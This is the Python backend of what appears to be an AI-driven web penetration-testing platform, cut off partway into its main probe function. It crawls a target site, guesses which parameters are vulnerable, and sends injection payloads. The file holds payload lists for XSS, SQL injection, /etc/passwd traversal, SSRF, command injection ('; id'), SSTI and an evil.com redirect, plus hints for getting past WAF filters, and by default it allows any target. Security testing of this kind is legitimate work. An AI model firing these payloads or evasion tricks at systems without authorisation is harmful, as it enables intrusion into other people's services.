"""AI 渗透测试平台后端服务。

提供：
1. 爬虫扫描目标 URL，提取带参数请求
2. AI 分析前端/后端请求，执行渗透测试
3. 展示渗透测试 payload 与过程步骤

安全边界：
- 默认允许任意已授权的 http/https 目标（仅在设置 BBA_REQUIRE_LOOPBACK_PROBES=1 时退回仅限 localhost）
- 爬虫与探测阶段严格同源锁定在目标 origin 内，禁止跳转到第三方域名
- 所有有状态探测由 operator 显式确认
- 不存储原始响应体
"""

from __future__ import annotations

import asyncio
import hashlib
import html
import json
import os
import re
import time
import urllib.parse
from dataclasses import dataclass, field
from typing import Any, Callable, Mapping

import httpx

# ── 安全边界 ──────────────────────────────────────────────

ALLOWED_HOSTS = {"127.0.0.1", "localhost", "0.0.0.0"}
MAX_TARGETS = 16
MAX_ROUTES = 128
MAX_PROBES = 256
MAX_FIELDS = 32
MAX_VALUE_LENGTH = 2048
REQUEST_TIMEOUT = 5.0

SENSITIVE_FIELDS = frozenset(
    {
        "password", "passwd", "secret", "token", "csrf", "csrf_token",
        "cookie", "session", "authorization", "auth", "bearer", "jwt",
        "api_key", "apikey",
    }
)

# 可发送的探测 family
SENDABLE_FAMILIES = (
    "reflected_xss",
    "stored_xss",
    "dom_xss_surface",
    "sql_injection",
    "ssrf_internal",
    "xxe_local_entity",
    "path_traversal",
    "csrf_state_change",
    "open_redirect",
    "logic_replay",
    "logic_boundary",
    "parameter_tampering",
    "workflow_state_machine",
    "command_injection",
    "ssti",
)

# 每个 family 对应的 payload 模板
PAYLOAD_TEMPLATES: dict[str, list[dict[str, str]]] = {
    "reflected_xss": [
        {"name": "HTML 注入标记", "payload": "<sift_xss_marker>", "description": "直接注入 HTML 标记，检测反射型 XSS"},
        {"name": "编码绕过", "payload": "%3Csift_xss_marker%3E", "description": "URL 编码绕过简单过滤器"},
        {"name": "双重编码", "payload": "%253Csift_xss_marker%253E", "description": "双重 URL 编码绕过 WAF"},
        {"name": "事件处理器", "payload": "<img src=x onerror=alert(1)>", "description": "img 标签事件处理器触发 JS"},
        {"name": "SVG 向量", "payload": "<svg onload=alert(1)>", "description": "SVG 标签 onload 事件"},
    ],
    "sql_injection": [
        {"name": "布尔盲注", "payload": "' OR '1'='1", "description": "经典布尔注入"},
        {"name": "联合查询", "payload": "' UNION SELECT NULL--", "description": "UNION 联合查询探测列数"},
        {"name": "注释绕过", "payload": "1'/**/OR/**/1=1--", "description": "注释符绕过空格过滤"},
        {"name": "编码绕过", "payload": "1%27%20OR%201%3D1--", "description": "URL 编码绕过 WAF"},
        {"name": "报错注入", "payload": "1' AND extractvalue(1,concat(0x7e,version()))--", "description": "报错注入获取版本"},
    ],
    "path_traversal": [
        {"name": "目录穿越", "payload": "../../../etc/passwd", "description": "经典目录穿越"},
        {"name": "编码穿越", "payload": "..%2f..%2f..%2fetc%2fpasswd", "description": "URL 编码绕过"},
        {"name": "双重编码穿越", "payload": "..%252f..%252fetc%252fpasswd", "description": "双重编码绕过 WAF"},
        {"name": "绝对路径", "payload": "/etc/passwd", "description": "直接使用绝对路径"},
    ],
    "ssrf_internal": [
        {"name": "内网探测", "payload": "http://127.0.0.1:8080/internal/metadata", "description": "访问内部元数据接口"},
        {"name": "localhost 探测", "payload": "http://localhost:8080/internal/metadata", "description": "使用 localhost 域名"},
        {"name": "IP 变体", "payload": "http://2130706433:8080/internal/metadata", "description": "整数 IP 绕过"},
    ],
    "command_injection": [
        {"name": "命令拼接", "payload": "; id", "description": "分号拼接命令"},
        {"name": "管道注入", "payload": "| whoami", "description": "管道执行命令"},
        {"name": "反引号注入", "payload": "`id`", "description": "反引号执行命令"},
    ],
    "ssti": [
        {"name": "模板表达式", "payload": "{{7*7}}", "description": "Jinja2 模板表达式"},
        {"name": "Python 对象", "payload": "{{config}}", "description": "访问 Flask config 对象"},
        {"name": "RCE 链", "payload": "{{''.__class__.__mro__[1].__subclasses__()}}", "description": "Python 对象链探测"},
    ],
    "open_redirect": [
        {"name": "同源跳转", "payload": "http://127.0.0.1:8080/redirect-sink", "description": "跳转到内部 sink"},
        {"name": "协议相对", "payload": "//evil.com", "description": "协议相对 URL 绕过"},
    ],
    "csrf_state_change": [
        {"name": "无 Token 提交", "payload": "amount=1", "description": "缺少 CSRF Token 的表单提交"},
        {"name": "伪造 Token", "payload": "amount=1&csrf_token=forged", "description": "伪造 CSRF Token"},
    ],
    "logic_replay": [
        {"name": "重复提交", "payload": "idempotency_key=replay-test", "description": "相同幂等键重复提交"},
        {"name": "变更幂等键", "payload": "idempotency_key=replay-test-2", "description": "使用不同幂等键"},
    ],
    "logic_boundary": [
        {"name": "零值边界", "payload": "quantity=0&price=10", "description": "数量为 0 的边界值"},
        {"name": "负值边界", "payload": "quantity=-1&price=10", "description": "负数量边界"},
        {"name": "零价格", "payload": "quantity=1&price=0", "description": "价格为 0 的边界"},
    ],
    "parameter_tampering": [
        {"name": "价格篡改", "payload": "price=0.01", "description": "篡改商品价格"},
        {"name": "数量篡改", "payload": "quantity=-100", "description": "篡改商品数量"},
        {"name": "角色篡改", "payload": "role=admin", "description": "篡改用户角色"},
    ],
    "workflow_state_machine": [
        {"name": "跳过审批", "payload": "action=approve&state=draft", "description": "跳过审批状态直接批准"},
        {"name": "状态回退", "payload": "action=submit&state=approved", "description": "已批准状态重新提交"},
    ],
    "authorization_object": [
        {"name": "对象 ID 遍历", "payload": "object_id=2", "description": "尝试访问其他用户对象"},
        {"name": "角色提升", "payload": "object_id=1&role=admin", "description": "尝试提升角色"},
    ],
    "xxe_local_entity": [
        {"name": "XXE 实体", "payload": "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY lab \"XXE_TEST\">]><root>&lab;</root>", "description": "XML 外部实体注入"},
    ],
    "stored_xss": [
        {"name": "HTML 注入标记", "payload": "<sift_xss_marker>", "description": "直接注入 HTML 标记，检测存储型 XSS"},
        {"name": "事件处理器", "payload": "<img src=x onerror=alert(1)>", "description": "img 标签事件处理器触发 JS"},
        {"name": "SVG 向量", "payload": "<svg onload=alert(1)>", "description": "SVG 标签 onload 事件"},
    ],
    "dom_xss_surface": [
        {"name": "HTML 注入标记", "payload": "<sift_xss_marker>", "description": "直接注入 HTML 标记，检测 DOM XSS"},
        {"name": "事件处理器", "payload": "<img src=x onerror=alert(1)>", "description": "img 标签事件处理器触发 JS"},
    ],
    "prototype_pollution": [
        {"name": "原型链直接污染", "payload": '{"__proto__":{"polluted":"yes"}}', "description": "通过 __proto__ 注入属性"},
        {"name": "构造器原型链绕过", "payload": '{"constructor":{"prototype":{"polluted":"yes"}}}', "description": "通过 constructor.prototype 绕过 __proto__ 黑名单"},
    ],
}

def _origin_tuple(parsed: urllib.parse.SplitResult) -> tuple[str, str, int]:
    scheme = (parsed.scheme or "").lower()
    host = (parsed.hostname or "").strip().lower()
    port = parsed.port if parsed.port is not None else (443 if scheme == "https" else 80)
    return (scheme, host, port)


def _validate_target_url(url: str, *, allowed_target_url: str | None = None) -> str:
    """验证目标 URL 格式、协议，并在同源范围内限制爬取/探测。"""
    parsed = urllib.parse.urlsplit(url)
    if parsed.scheme not in ("http", "https"):
        raise ValueError("仅支持 http/https 协议")
    host = (parsed.hostname or "").strip().lower()
    if not host:
        raise ValueError("目标 URL 缺少有效主机名")
    if os.environ.get("BBA_REQUIRE_LOOPBACK_PROBES") == "1":
        if host not in ALLOWED_HOSTS and not host.endswith(".localhost"):
            raise ValueError(f"目标主机 {host} 不在允许范围内（仅限 localhost/127.0.0.1）")
    if allowed_target_url:
        base = urllib.parse.urlsplit(allowed_target_url)
        if _origin_tuple(parsed) != _origin_tuple(base):
            raise ValueError(f"目标主机 {host} 超出当前目标同源范围")
    return url


def _safe_field(field: str) -> str | None:
    """检查字段名是否安全（非敏感字段）。"""
    f = field.lower().strip()
    if f in SENSITIVE_FIELDS:
        return None
    return field


def _safe_value(value: str) -> str:
    """截断过长的值。"""
    return value[:MAX_VALUE_LENGTH]


def _sha256(obj: Any) -> str:
    """计算对象 SHA256。"""
    return hashlib.sha256(json.dumps(obj, ensure_ascii=False, sort_keys=True).encode()).hexdigest()


def _extract_tech_fingerprints(headers: Mapping[str, Any], body: str, url: str) -> list[dict[str, str | None]]:
    """从响应头、Cookie 与页面内容提取服务组件和显式版本号线索。"""
    items: list[dict[str, str | None]] = []
    seen: set[tuple[str, str | None]] = set()

    def add(component: str, category: str, version: str | None, evidence: str) -> None:
        key = (component, version)
        if key in seen:
            return
        seen.add(key)
        items.append({"component": component, "category": category, "version": version, "evidence": evidence[:120]})

    lower_headers = {str(k).lower(): str(v) for k, v in (headers or {}).items()}
    server = lower_headers.get("server", "")
    if server:
        m = re.search(r"([A-Za-z0-9_.-]+?)/([\d.]+)", server)
        add(m.group(1) if m else server.split("/")[0], "server", m.group(2) if m else None, f"Server: {server}")
    powered = lower_headers.get("x-powered-by", "")
    if powered:
        m = re.search(r"([A-Za-z0-9_.-]+?)(?:/([\d.]+))?$", powered)
        add(m.group(1) if m else powered, "runtime", m.group(2) if (m and m.group(2)) else None, f"X-Powered-By: {powered}")
    set_cookie = lower_headers.get("set-cookie", "")
    if "jsessionid" in set_cookie.lower():
        add("Java Servlet", "runtime", None, "Cookie JSESSIONID")
    if "rememberme=deleteme" in set_cookie.lower():
        add("Apache Shiro", "framework", None, "Set-Cookie rememberMe=deleteMe")

    sample = f"{url}\n{body[:65536]}"
    patterns = (
        ("ylcms", "cms", r"\bylcms(?:[\s/_-]*v?(\d+\.\d+(?:\.\d+)*))?"),
        ("JEAF", "framework", r"\bjeaf(?:[\s/_-]*v?(\d+\.\d+(?:\.\d+)*))?"),
        ("Spring Boot", "framework", r"Whitelabel Error Page|spring-boot(?:[-_/](\d+\.\d+(?:\.\d+)?))?"),
        ("Alibaba Druid", "component", r"Druid Stat Index|druidVersion[\"':\s]+([\d.]+)"),
        ("ThinkPHP", "framework", r"ThinkPHP(?:\s*V?([\d.]+))?"),
        ("jQuery", "frontend", r"jquery[-./@]?v?(\d+\.\d+\.\d+)(?:\.min)?\.js"),
        ("Vue.js", "frontend", r"vue(?:\.runtime)?(?:[-./@]v?(\d+\.\d+\.\d+))?(?:\.min)?\.js"),
    )
    for comp, cat, pat in patterns:
        m = re.search(pat, sample, re.I)
        if m:
            ver = m.group(1) if (m.lastindex and m.group(1)) else None
            add(comp, cat, ver, m.group(0))
    return items


def _extract_links_forms(html_text: str, base_url: str) -> tuple[list[str], list[dict[str, Any]]]:
    """从 HTML 中提取链接和表单（含上传表单与认证表单语义标记）。"""
    links: list[str] = []
    forms: list[dict[str, Any]] = []

    # 提取 <a href="...">
    for match in re.finditer(r'<a\s+[^>]*href=["\']([^"\']+)["\']', html_text, re.I):
        href = match.group(1)
        if href.startswith(("#", "javascript:", "mailto:")):
            continue
        links.append(urllib.parse.urljoin(base_url, href))

    # 提取 <form ...>
    form_pattern = re.compile(r'<form\s+([^>]*)>(.*?)</form>', re.I | re.S)
    for form_match in form_pattern.finditer(html_text):
        attrs = form_match.group(1)
        body = form_match.group(2)
        action_match = re.search(r'action=["\']([^"\']*)["\']', attrs, re.I)
        method_match = re.search(r'method=["\']([^"\']*)["\']', attrs, re.I)
        enctype_match = re.search(r'enctype=["\']([^"\']*)["\']', attrs, re.I)
        action = action_match.group(1) if action_match else ""
        method = (method_match.group(1) if method_match else "GET").upper()
        enctype = (enctype_match.group(1) if enctype_match else "application/x-www-form-urlencoded").lower()
        has_file_input = bool(re.search(r'<input\b[^>]*type=["\']?file["\']?', body, re.I)) or ("multipart/form-data" in enctype)
        has_password_input = bool(re.search(r'<input\b[^>]*type=["\']?password["\']?', body, re.I))
        fields: dict[str, str] = {}
        for input_match in re.finditer(r'<input\s+([^>]*)>', body, re.I):
            input_attrs = input_match.group(1)
            name_match = re.search(r'name=["\']([^"\']*)["\']', input_attrs, re.I)
            value_match = re.search(r'value=["\']([^"\']*)["\']', input_attrs, re.I)
            if name_match:
                name = name_match.group(1)
                value = value_match.group(1) if value_match else ""
                if _safe_field(name):
                    fields[name] = _safe_value(value)
        forms.append({
            "action": urllib.parse.urljoin(base_url, action),
            "method": method,
            "enctype": enctype,
            "has_file_upload": has_file_input,
            "has_auth_fields": has_password_input,
            "fields": fields,
        })

    return links, forms


def _parse_query_params(url: str) -> dict[str, str]:
    """解析 URL 查询参数。"""
    parsed = urllib.parse.urlsplit(url)
    return dict(urllib.parse.parse_qsl(parsed.query, keep_blank_values=True))


async def crawl_target(target_url: str) -> dict[str, Any]:
    """爬虫扫描目标 URL，提取带参数请求。"""
    target_url = _validate_target_url(target_url)
    routes: list[dict[str, Any]] = []
    seen_urls: set[str] = set()
    queue = [target_url]
    fingerprints_map: dict[tuple[str, str | None], dict[str, str | None]] = {}

    async with httpx.AsyncClient(timeout=REQUEST_TIMEOUT, follow_redirects=False) as client:
        while queue and len(routes) < MAX_ROUTES:
            current = queue.pop(0)
            if current in seen_urls:
                continue
            seen_urls.add(current)

            try:
                resp = await client.get(current)
            except Exception:
                continue

            for fp in _extract_tech_fingerprints(resp.headers, resp.text, current):
                fingerprints_map[(str(fp["component"]), fp["version"])] = fp

            # 提取查询参数
            query_params = _parse_query_params(current)
            route = {
                "method": "GET",
                "url": current,
                "path": urllib.parse.urlsplit(current).path,
                "query_params": query_params,
                "status": resp.status_code,
                "content_type": resp.headers.get("content-type", ""),
            }
            routes.append(route)

            # 解析 HTML 提取链接和表单
            if "html" in str(resp.headers.get("content-type", "")).lower():
                links, forms = _extract_links_forms(resp.text, current)
                for link in links:
                    try:
                        _validate_target_url(link, allowed_target_url=target_url)
                    except ValueError:
                        continue
                    if link not in seen_urls and len(queue) + len(routes) < MAX_ROUTES:
                        queue.append(link)
                for form in forms:
                    try:
                        _validate_target_url(form["action"], allowed_target_url=target_url)
                    except ValueError:
                        continue
                    form_route = {
                        "method": form["method"],
                        "url": form["action"],
                        "path": urllib.parse.urlsplit(form["action"]).path,
                        "query_params": form["fields"],
                        "status": 0,
                        "content_type": form.get("enctype") or "application/x-www-form-urlencoded",
                        "form_fields": form["fields"],
                        "has_file_upload": bool(form.get("has_file_upload")),
                        "has_auth_fields": bool(form.get("has_auth_fields")),
                    }
                    routes.append(form_route)

    # 去重
    unique_routes: list[dict[str, Any]] = []
    seen_keys: set[tuple[str, str, str]] = set()
    for route in routes:
        key = (route["method"], route["path"], json.dumps(sorted(route.get("query_params", {}).items()), ensure_ascii=False))
        if key not in seen_keys:
            seen_keys.add(key)
            unique_routes.append(route)

    manifest = {
        "target_url": target_url,
        "route_count": len(unique_routes),
        "get_count": sum(1 for r in unique_routes if r["method"] == "GET"),
        "post_count": sum(1 for r in unique_routes if r["method"] == "POST"),
        "routes": unique_routes[:MAX_ROUTES],
        "fingerprints": list(fingerprints_map.values()),
        "scan_sha256": _sha256(unique_routes[:MAX_ROUTES]),
        "timestamp": time.time(),
    }
    return manifest


async def analyze_target(manifest: dict[str, Any]) -> dict[str, Any]:
    """AI 分析扫描结果，生成渗透测试计划。"""
    routes = manifest.get("routes", [])
    analysis: dict[str, Any] = {
        "target_url": manifest.get("target_url", ""),
        "route_count": len(routes),
        "get_count": manifest.get("get_count", 0),
        "post_count": manifest.get("post_count", 0),
        "potential_vulnerabilities": [],
        "analysis_steps": [],
        "recommended_families": [],
    }

    for route in routes:
        path = route.get("path", "")
        method = route.get("method", "GET")
        params = route.get("query_params", {}) or route.get("form_fields", {})

        # 分析每个路由的潜在漏洞
        route_analysis: dict[str, Any] = {
            "method": method,
            "path": path,
            "url": route.get("url", ""),
            "params": list(params.keys()),
            "potential_vulns": [],
        }

        # 检查路径关键词与扩展攻击面（上传 / 认证 / SSRF 加载 / XML）
        path_lower = path.lower()
        if "search" in path_lower or "query" in path_lower or "q" in params or "keyword" in params:
            route_analysis["potential_vulns"].append({
                "family": "reflected_xss",
                "confidence": "high",
                "reason": "搜索/查询参数通常反射到页面",
            })
            route_analysis["potential_vulns"].append({
                "family": "sql_injection",
                "confidence": "medium",
                "reason": "查询参数可能直接拼接 SQL",
            })
        if "id" in params or "object_id" in params or "siteid" in {k.lower() for k in params}:
            route_analysis["potential_vulns"].append({
                "family": "sql_injection",
                "confidence": "high",
                "reason": "ID 参数通常是 SQL 注入入口",
            })
            route_analysis["potential_vulns"].append({
                "family": "authorization_object",
                "confidence": "medium",
                "reason": "对象/站点 ID 可能存在越权访问",
            })
        if "url" in params or "target" in params or "link" in params or "src" in params or "load" in path_lower or "fetch" in path_lower:
            route_analysis["potential_vulns"].append({
                "family": "ssrf_internal",
                "confidence": "high",
                "reason": "URL/加载类路由或参数可能触发服务端请求",
            })
            route_analysis["potential_vulns"].append({
                "family": "open_redirect",
                "confidence": "medium",
                "reason": "URL 参数可能用于跳转",
            })
        if "xml" in params or "data" in params or "xml" in str(route.get("content_type", "")).lower():
            route_analysis["potential_vulns"].append({
                "family": "xxe_local_entity",
                "confidence": "medium",
                "reason": "XML 接口或参数可能存在 XXE 风险",
            })
        if "file" in params or "path" in params or "filename" in params:
            route_analysis["potential_vulns"].append({
                "family": "path_traversal",
                "confidence": "high",
                "reason": "文件路径参数可能目录穿越",
            })
        if "quantity" in params or "price" in params or "amount" in params:
            route_analysis["potential_vulns"].append({
                "family": "logic_boundary",
                "confidence": "high",
                "reason": "交易参数可能存在边界漏洞",
            })
            route_analysis["potential_vulns"].append({
                "family": "parameter_tampering",
                "confidence": "high",
                "reason": "交易参数可能被篡改",
            })
        if "action" in params or "state" in params or "status" in params:
            route_analysis["potential_vulns"].append({
                "family": "workflow_state_machine",
                "confidence": "medium",
                "reason": "状态参数可能被跳过",
            })
        if "message" in params or "comment" in params or "content" in params:
            route_analysis["potential_vulns"].append({
                "family": "reflected_xss",
                "confidence": "high",
                "reason": "内容参数可能反射到页面",
            })
            route_analysis["potential_vulns"].append({
                "family": "stored_xss",
                "confidence": "medium",
                "reason": "内容参数可能存储 XSS",
            })
        if "xml" in params or "data" in params:
            route_analysis["potential_vulns"].append({
                "family": "xxe_local_entity",
                "confidence": "medium",
                "reason": "XML 数据可能 XXE",
            })
        if "cmd" in params or "command" in params or "exec" in params:
            route_analysis["potential_vulns"].append({
                "family": "command_injection",
                "confidence": "high",
                "reason": "命令参数可能命令注入",
            })
        if "template" in params:
            route_analysis["potential_vulns"].append({
                "family": "ssti",
                "confidence": "medium",
                "reason": "模板参数可能 SSTI",
            })
        if "name" in params:
            route_analysis["potential_vulns"].append({
                "family": "stored_xss",
                "confidence": "medium",
                "reason": "名称参数可能存储 XSS",
            })
        if "idempotency_key" in params or "operation" in params:
            route_analysis["potential_vulns"].append({
                "family": "logic_replay",
                "confidence": "medium",
                "reason": "幂等键可能被重放",
            })
        if method == "POST" and not any(k in params for k in ["csrf_token", "csrf"]):
            route_analysis["potential_vulns"].append({
                "family": "csrf_state_change",
                "confidence": "medium",
                "reason": "POST 表单可能缺少 CSRF 防护",
            })

        # 去重 family
        seen_families: set[str] = set()
        route_analysis["potential_vulns"] = [
            v for v in route_analysis["potential_vulns"]
            if v["family"] not in seen_families and not seen_families.add(v["family"])
        ]

        if route_analysis["potential_vulns"]:
            analysis["potential_vulnerabilities"].append(route_analysis)
            for vuln in route_analysis["potential_vulns"]:
                if vuln["family"] not in analysis["recommended_families"]:
                    analysis["recommended_families"].append(vuln["family"])

    analysis["fingerprints"] = list(manifest.get("fingerprints", []))
    analysis["surface_inventory"] = {
        "file_upload_routes": [r.get("path") for r in routes if r.get("has_file_upload")],
        "auth_routes": [r.get("path") for r in routes if r.get("has_auth_fields") or any(k in str(r.get("path", "")).lower() for k in ("login", "sitemanage", "admin"))],
        "xml_routes": [r.get("path") for r in routes if "xml" in str(r.get("content_type", "")).lower() or "xml" in (r.get("query_params", {}) or {})],
        "loader_or_ssrf_routes": [r.get("path") for r in routes if any(k in str(r.get("path", "")).lower() for k in ("load", "fetch", "proxy"))],
    }

    # 生成分析步骤
    analysis["analysis_steps"] = [
        {
            "step": 1,
            "title": "目标扫描",
            "description": f"扫描目标 {manifest.get('target_url', '')}，发现 {len(routes)} 条路由",
            "details": f"GET: {manifest.get('get_count', 0)} 条, POST: {manifest.get('post_count', 0)} 条",
        },
        {
            "step": 2,
            "title": "参数提取",
            "description": f"从 {len(routes)} 条路由中提取了参数",
            "details": "分析每个路由的查询参数和表单字段",
        },
        {
            "step": 3,
            "title": "漏洞面分析",
            "description": f"识别出 {len(analysis['potential_vulnerabilities'])} 个潜在漏洞面",
            "details": f"涉及 {len(analysis['recommended_families'])} 类漏洞",
        },
        {
            "step": 4,
            "title": "渗透测试计划",
            "description": "基于漏洞面生成渗透测试计划",
            "details": f"推荐测试: {', '.join(analysis['recommended_families'])}",
        },
    ]

    analysis["analysis_sha256"] = _sha256(analysis)
    return analysis


def _status_class(status: int) -> str:
    if 200 <= status < 300:
        return "2xx"
    if 300 <= status < 400:
        return "3xx"
    if 400 <= status < 500:
        return "4xx"
    if 500 <= status < 600:
        return "5xx"
    return "other"


def _length_bucket(length: int) -> str:
    if length == 0:
        return "0"
    if length < 256:
        return "1_255"
    if length < 4096:
        return "256_4095"
    return "4096_plus"


def _typed_signal(family: str, body: str, payload: str, headers: Mapping[str, str], status: int) -> tuple[bool, str]:
    """返回严格、family-specific 的响应信号；禁止使用宽泛单词作为 oracle。"""
    decoded_payload = urllib.parse.unquote(urllib.parse.unquote(payload))
    if family in {"reflected_xss", "stored_xss", "dom_xss_surface"}:
        if ("<" in decoded_payload or "onerror=" in decoded_payload.lower() or "onload=" in decoded_payload.lower()) and decoded_payload in body:
            return True, "exact_markup_reflection"
        return False, "no_exact_markup_reflection"
    if family == "sql_injection":
        patterns = (
            r"SQL syntax.*MySQL",
            r"You have an error in your SQL syntax",
            r"(?:PDOException|SQLSTATE\[[0-9A-Z]+\])",
            r"(?:sqlite3?\.OperationalError|near \"[^\"]+\": syntax error)",
        )
        for pattern in patterns:
            if re.search(pattern, body, re.I | re.S):
                return True, "strict_sql_error_signature"
        return False, "no_strict_sql_error_signature"
    if family == "path_traversal":
        if re.search(r"(?:^|\n)root:[^\n:]*:[0-9]+:[0-9]+:", body) or "SIFT_TRAVERSAL_MARKER" in body:
            return True, "passwd_shape_or_lab_marker"
        return False, "no_passwd_shape_or_lab_marker"
    if family == "ssrf_internal":
        if re.search(r"\bINTERNAL_ONLY\b|SIFT_INTERNAL_METADATA", body):
            return True, "explicit_internal_metadata_marker"
        return False, "no_internal_metadata_marker"
    if family == "xxe_local_entity":
        if "XXE_TEST" in body or "SIFT_XXE_ENTITY" in body:
            return True, "explicit_xxe_entity_marker"
        return False, "no_xxe_entity_marker"
    if family == "command_injection":
        if re.search(r"\buid=[0-9]+\([^\n)]*\)", body) or "SIFT_COMMAND_MARKER" in body:
            return True, "command_identity_shape_or_lab_marker"
        return False, "no_command_identity_shape_or_lab_marker"
    if family == "ssti":
        if "{{7*7}}" in payload and re.search(r"(?<![0-9])49(?![0-9])", body):
            return True, "evaluated_arithmetic_result"
        if "SIFT_SSTI_EVALUATED" in body:
            return True, "explicit_ssti_marker"
        return False, "no_evaluated_template_result"
    if family == "open_redirect":
        location = str(headers.get("location", ""))
        if 300 <= status < 400 and location and (payload in location or decoded_payload in location):
            return True, "candidate_location_matches"
        return False, "no_candidate_location_match"
    exact_markers = {
        "csrf_state_change": ("SIFT_STATE_CHANGED", "state_changed"),
        "logic_replay": ("REPLAY_ACCEPTED", "SIFT_REPLAY_ACCEPTED"),
        "logic_boundary": ("ORDER_TAMPER", "SIFT_ORDER_TAMPER"),
        "parameter_tampering": ("SIFT_PARAMETER_TAMPERED", "ORDER_TAMPER"),
        "workflow_state_machine": ("WORKFLOW_BYPASS", "SIFT_WORKFLOW_BYPASS"),
        "authorization_object": ("AUTHZ_BYPASS", "SIFT_AUTHZ_BYPASS"),
        "prototype_pollution": ("SIFT_PROTO_POLLUTED", "PROTO_CONSTRUCTOR_BYPASS_SUCCESS"),
    }
    markers = exact_markers.get(family, ())
    for marker in markers:
        if marker in body:
            return True, f"explicit_marker:{marker}"
    return False, "no_family_specific_marker"


def _response_projection(response: httpx.Response, family: str, payload: str) -> dict[str, Any]:
    """只保留 bounded response projection；body 只用于本地判断和哈希，不出报告。"""
    body = response.text
    signal, signal_reason = _typed_signal(family, body, payload, response.headers, response.status_code)
    return {
        "status": int(response.status_code),
        "status_class": _status_class(int(response.status_code)),
        "content_type": str(response.headers.get("content-type", "")).split(";", 1)[0].lower(),
        "length_bucket": _length_bucket(len(body)),
        "body_sha256": hashlib.sha256(body.encode("utf-8", errors="replace")).hexdigest(),
        "location_present": bool(response.headers.get("location")),
        "typed_signal": signal,
        "typed_signal_reason": signal_reason,
    }


def _detect_waf_block(response: httpx.Response, family: str) -> dict[str, Any]:
    """检测 WAF / 安全拦截签名并返回结构化诊断摘要（不持久化原始响应体）。"""
    status = int(response.status_code)
    headers_lower = {str(k).lower(): str(v) for k, v in response.headers.items()}
    body = response.text[:8192]
    signatures = (
        ("Cloudflare", r"cloudflare|cf-ray|attention required"),
        ("Aliyun WAF", r"aliyun|alicdn|waf|blocked by"),
        ("Safedog/Yunsuo", r"safedog|yunsuo|安全狗|云锁"),
        ("ModSecurity", r"mod_security|modsecurity|not acceptable"),
        ("Generic WAF", r"access denied|web application firewall|非法请求|疑似攻击|拦截"),
    )
    matched_vendor = None
    sample = f"{headers_lower.get('server', '')}\n{body}"
    for vendor, pat in signatures:
        if re.search(pat, sample, re.I):
            matched_vendor = vendor
            break
    blocked = status in (403, 406, 429) or (status >= 400 and matched_vendor is not None)
    evasion_hints = []
    if blocked:
        if family == "sql_injection":
            evasion_hints = ["comment_inject", "case_alternate", "url_double_encode", "hpp", "chunked_transfer"]
        elif family in {"reflected_xss", "stored_xss", "dom_xss_surface"}:
            evasion_hints = ["tag_alternate", "attribute_breakout", "case_alternate", "url_double_encode"]
        elif family == "path_traversal":
            evasion_hints = ["nested_strip_bypass", "double_encoding", "dot_slash_normalization"]
        else:
            evasion_hints = ["url_double_encode", "content_type_switch"]
    return {
        "waf_detected": blocked,
        "status": status,
        "vendor": matched_vendor,
        "evasion_hints": evasion_hints,
    }


def _typed_oracle(family: str, control: Mapping[str, Any], candidate: Mapping[str, Any], negative: Mapping[str, Any]) -> dict[str, Any]:
    """matched-negative oracle：candidate 必须有严格信号，control/negative 必须干净。"""
    candidate_signal = bool(candidate.get("typed_signal"))
    control_clean = not bool(control.get("typed_signal"))
    negative_clean = not bool(negative.get("typed_signal"))
    matched = candidate_signal and control_clean and negative_clean
    return {
        "matched": matched,
        "candidate_signal": candidate_signal,
        "control_clean": control_clean,
        "negative_clean": negative_clean,
        "shape_delta": candidate.get("body_sha256") != control.get("body_sha256"),
        "reason": candidate.get("typed_signal_reason", "no_family_specific_marker") if matched else "matched_negative_or_control_not_clean",
        "evidence_sha256": _sha256({
            "family": family,
            "control": dict(control),
            "candidate": dict(candidate),
            "negative": dict(negative),
        }),
    }


def build_probe_plan(
    manifest: Mapping[str, Any],
    analysis: Mapping[str, Any],
    max_logical_probes: int = MAX_PROBES,
    *,
    static_hints: Any | None = None,
) -> list[dict[str, Any]]:
    """建立固定的 route/param/family 机会集，支持白盒 static_hints 优先注入。"""
    target_url = str(manifest.get("target_url", ""))
    _validate_target_url(target_url)
    route_families: dict[tuple[str, str], list[str]] = {}
    for item in analysis.get("potential_vulnerabilities", []) or []:
        key = (str(item.get("method", "GET")).upper(), str(item.get("path", "")))
        route_families[key] = [
            str(v.get("family")) for v in item.get("potential_vulns", [])
            if str(v.get("family")) in PAYLOAD_TEMPLATES
        ]
    recommended = [str(f) for f in analysis.get("recommended_families", []) if str(f) in PAYLOAD_TEMPLATES]

    _path_families: dict[str, list[str]] = {}
    _family_strategies: dict[str, str] = {}
    if static_hints is not None:
        _path_families = {k: list(v) for k, v in (getattr(static_hints, "path_families", {}) or {}).items()}
        _family_strategies = dict(getattr(static_hints, "family_strategies", {}) or {})

    guided_plan: list[dict[str, Any]] = []
    normal_plan: list[dict[str, Any]] = []
    limit = max(0, min(int(max_logical_probes), MAX_PROBES))

    for route in list(manifest.get("routes", []))[:MAX_ROUTES]:
        method = str(route.get("method", "GET")).upper()
        path_str = str(route.get("path", ""))
        url = str(route.get("url", ""))
        try:
            _validate_target_url(url, allowed_target_url=target_url)
        except ValueError:
            continue
        params = route.get("query_params", {}) or route.get("form_fields", {})
        base_fams = list(route_families.get((method, path_str), recommended))
        static_fams = [
            f for f in (_path_families.get(path_str.lower(), []) or _path_families.get("*", []))
            if f in PAYLOAD_TEMPLATES
        ]
        combined_fams = list(dict.fromkeys(static_fams + base_fams))

        for param_name in params:
            if not _safe_field(str(param_name)):
                continue
            for family in combined_fams:
                if family not in PAYLOAD_TEMPLATES:
                    continue
                route_copy = dict(route)
                is_guided = family in static_fams
                if family in _family_strategies:
                    route_copy["recommended_strategy"] = _family_strategies[family]
                entry = {
                    "route": route_copy,
                    "family": family,
                    "param": str(param_name),
                    "static_guided": is_guided,
                }
                if is_guided:
                    guided_plan.append(entry)
                else:
                    normal_plan.append(entry)
                if len(guided_plan) + len(normal_plan) >= limit:
                    return (guided_plan + normal_plan)[:limit]
    return (guided_plan + normal_plan)[:limit]


def _fail_closed_decision(reason: str) -> dict[str, Any]:
    return {
        "ai_available": False,
        "probe_variant_ref": "none",
        "next_action": "abstain",
        "safe_to_send": "0",
        "confidence": 0.0,
        "reason": reason,
    }


async def _send_probe_request(client: httpx.AsyncClient, method: str, url: str, params: Mapping[str, Any]) -> httpx.Response:
    _validate_target_url(url)
    if method == "POST":
        return await client.post(url, data=dict(params))
    test_url = url.split("?", 1)[0]
    return await client.get(test_url, params=dict(params))


async def run_pen_test(
    manifest: dict[str, Any],
    analysis: dict[str, Any],
    *,
    decision_provider: Callable[..., dict[str, Any]] | None = None,
